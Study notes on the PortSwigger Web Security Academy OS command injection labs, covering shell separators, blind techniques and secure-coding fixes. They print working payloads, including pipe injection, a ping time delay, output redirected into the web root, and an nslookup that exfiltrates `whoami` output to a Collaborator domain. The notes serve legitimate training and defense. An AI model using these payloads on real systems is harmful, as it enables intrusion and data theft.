# PortSwigger — OS Command Injection Study Notes

> Transitioning from 10 years of IT development at a foreign bank → Application Security (AppSec)
> Tool: Burp Suite Community Edition
> Topic: **OS Command Injection**

---

## 1. OS Command Injection Overview

When a web app **puts user input into a system (shell) command and executes it**, an attacker can inject extra commands to run on the server. If SQLi is "injecting into a query," this is "injecting into an OS command."

```
Original:  stockreport.pl 5 1           (productId=5, storeId=1)
Attack:    storeId=1; whoami
     →     stockreport.pl 5 1; whoami    → whoami also executes
```

- `whoami` = the account running the command. The classic proof of "command executed" (e.g. `peter-B2HlTm`)
- Other checks: `id` (uid/gid), `pwd` (current path), `ls` (file list)

---

## 2. Command Separator Characters

The key characters, equivalent to SQLi's `--` and `'`.

| Char | Meaning |
|---|---|
| `;` | end previous command, run the next (sequential) |
| `&` | run previous in background, run the next too |
| `&&` | run next if previous **succeeds** (AND) |
| `\|\|` | run next if previous **fails** (OR) |
| `\|` | pipe previous command's **stdout** into next command's **stdin** |
| `` `cmd` `` or `$(cmd)` | command substitution — inner runs first and is replaced by its output |

---

## 3. Labs

| Lab | Signal | Key payload |
|---|---|---|
| simple case | result shown directly in response | `storeId=1\|whoami` |
| blind - time delays | confirm via **response delay** | `email=x\|\|ping+-c+10+127.0.0.1\|\|` |
| blind - output redirection | save output **to a file**, then read it | `email=\|\|whoami>/var/www/images/output.txt\|\|` |
| blind - OOB interaction | confirm via **DNS lookup** | `email=x\|\|nslookup+x.<Collaborator>\|\|` |
| blind - OOB exfiltration | **embed data** in DNS lookup | `email=x\|\|nslookup+` + `` `whoami` `` + `.<Collaborator>\|\|` |

### 3.1 Simple case
Result appears directly in the response.
```
productId=5&storeId=1|whoami
→ response: peter-B2HlTm  (current user)
```
> Here `|` (pipe) connects left stdout to right stdin. `whoami` doesn't read input, so the left output is discarded and the response carries **only the rightmost command's (whoami) output**.

### 3.2 Blind - time delays
When results aren't visible, confirm execution via a **time delay**.
```
email=x||ping+-c+10+127.0.0.1||
```
- `ping -c 10 127.0.0.1` → pings itself 10 times → ~10s delay
- ~10,000ms response = success (check the time at the bottom-right of Burp's Response panel)

### 3.3 Blind - output redirection
When delay is ambiguous and results aren't visible, **save output to a file**, then read that file.
```
① feedback request: email=||whoami>/var/www/images/output.txt||
② image request:    filename=output.txt   → whoami result appears in response
```
- `>` = output redirect (save to file instead of screen)
- Save to a writable web root (`/var/www/images/`) → read via the image loader

### 3.4 Blind - OOB interaction (Collaborator required)
When response/file/delay are all blocked (esp. **asynchronous execution**), make the server **send a DNS lookup externally**.
```
email=x||nslookup+x.<Collaborator-subdomain>||
```
- In Repeater, right-click → **Insert Collaborator payload** to insert the subdomain
- Success when the DNS lookup reaches Collaborator
- ⚠️ **Burp Collaborator is Pro-only** → can't practice on Community (understand conceptually)

### 3.5 Blind - OOB data exfiltration (Collaborator required)
One step beyond OOB — **embed the command's actual output** in the DNS subdomain.
```
email=x||nslookup+`whoami`.<Collaborator-subdomain>||
```
- Backtick `whoami` runs first → result is prepended to the domain
- Lookup like `peter.abc123.oastify.com` → read `peter` from the subdomain in Collaborator logs
- `$(whoami)` works the same as `` `...` ``
- Spaces aren't allowed in DNS, so mainly **short values without spaces**

---

## 4. The `||` Sandwich Pattern (important)

Why blind payloads are wrapped in `||...||`.

```
email=x||my-command||
      │           │
      │           └─ trailing ||: neutralizes the original command's "leftover tail" (prevents syntax error)
      └─ leading ||: terminates the original command (x fails) and starts my command
```

- **Leading `||`**: `x` (a dummy, to force failure) fails → being OR, the next (my command) runs.
  - A valid value (`test@gmail.net`) would **succeed**, so the rest wouldn't run → hence the dummy `x`.
- **Trailing `||`**: separates the backend's original trailing args/command as "a command to run if my command fails" → my command succeeds, so it won't run → only my command runs cleanly.

> The point is using `||` (on failure), not `&&` (on success). **Deliberately fail** the front to guarantee the back runs.

---

## 5. Concept Highlights

### 🔹 How pipe (`|`) actually works
Connects left stdout to right stdin. The response carries **the rightmost command's output**. `whoami`/`id`/`pwd` don't read input, so content piped from the left is ignored.

### 🔹 127.0.0.1 (loopback address)
An IP pointing to "itself." Traffic never leaves the network and returns to the host (= localhost). Why `ping 127.0.0.1` in the time-delay lab: no external server needed, not blocked by firewalls, always responds — stable delay generation. The whole `127.0.0.0/8` is loopback, but `127.0.0.1` is conventional.

### 🔹 `>` output redirect
Saves command output to a file instead of screen. In blind situations, save the result to a **readable location** (web root), then read that file via a separate request.

### 🔹 Command substitution (`` `cmd` `` / `$(cmd)`)
The inner command runs first and is **replaced by its output**. In OOB exfiltration, `nslookup \`whoami\`.domain` → the `whoami` result is prepended to the domain, creating a data-leak channel.

### 🔹 Asynchronous execution & the need for OOB
If the command runs **separately (async)** from the response, even a delay won't affect the response. When response/file/time are all blocked, the last resort is **OOB (DNS)**.

---

## 6. Burp Collaborator

### What it is
Burp's **external signal-receiving server**. Issues a unique domain (`xxxx.oastify.com`) and captures **DNS/HTTP requests** sent to it. Plays the "attacker's external domain" role in OOB attacks.

### Workflow (for OOB attacks)
```
1. Insert a Collaborator subdomain into the payload (right-click → Insert Collaborator payload)
2. Send → the server attempts a DNS lookup to that domain
3. In Burp → Collaborator tab, click Poll now
4. If a DNS interaction is captured → command execution confirmed (= success)
5. For exfiltration, read the data (e.g. whoami result) embedded in the lookup's subdomain
```

### Why DNS
- DNS lookups **pass firewalls easily** (most networks allow DNS)
- Usable as an "outbound" channel even when response/file/time signals are all blocked

### ⚠️ Community Edition limitation
- **Collaborator is Burp Suite Professional only.** Not in Community.
- No/disabled `Insert Collaborator payload` menu → because it's Community.
- **Free alternative**: OOB tools like Interactsh (projectdiscovery) can receive DNS lookups, but the lab's "Solved" banner is Collaborator-based and may not light up.
- **During BSCP exam**: Burp Suite Professional is provided free during the exam, so Collaborator is available. (Check PortSwigger's policy.)

### Core point
What's assessed is not the "button click" but the **decision flow**:
> Not visible in response → can't exfil to file → delay won't work (async) → **switch to OOB** → `||nslookup x.domain||` → to also exfiltrate data, prepend `` `whoami` `` to the domain

Once you know this flow, payload construction is identical to the earlier labs.

---

## 7. Developer Takeaways

| Vulnerability | Secure implementation |
|---|---|
| Concatenating user input into shell commands | **Use APIs that avoid the shell** (handle with language built-ins) |
| When command execution is unavoidable | Pass args as an **array** and disable shell interpretation (`shell=False`, `ProcessBuilder` with separate args) |
| No input validation | Strict **allowlist-based** validation (permitted values only) |
| Exposing verbose errors/output | Even blind is breakable via OOB → the root fix is input-command separation |
| Write access to web root | output redirection abuse → least privilege, separate write paths |

> **Core principle**: like Prepared Statements for SQLi, the root defense is **separating input from the command (code)**. Avoid OS commands entirely where possible, using language APIs instead. Blacklist character filters get bypassed.

---

## OS Command Injection Progress

- [x] Simple case
- [x] Blind - time delays
- [x] Blind - output redirection
- [ ] Blind - OOB interaction (conceptual, needs Collaborator)
- [ ] Blind - OOB data exfiltration (conceptual, needs Collaborator)

**Next topics**: SSRF → XSS → XXE → JWT

---

> ⚠️ All techniques in these notes were used only in the **authorized lab environment** of PortSwigger Web Security Academy.
> Testing other systems without authorization is illegal.
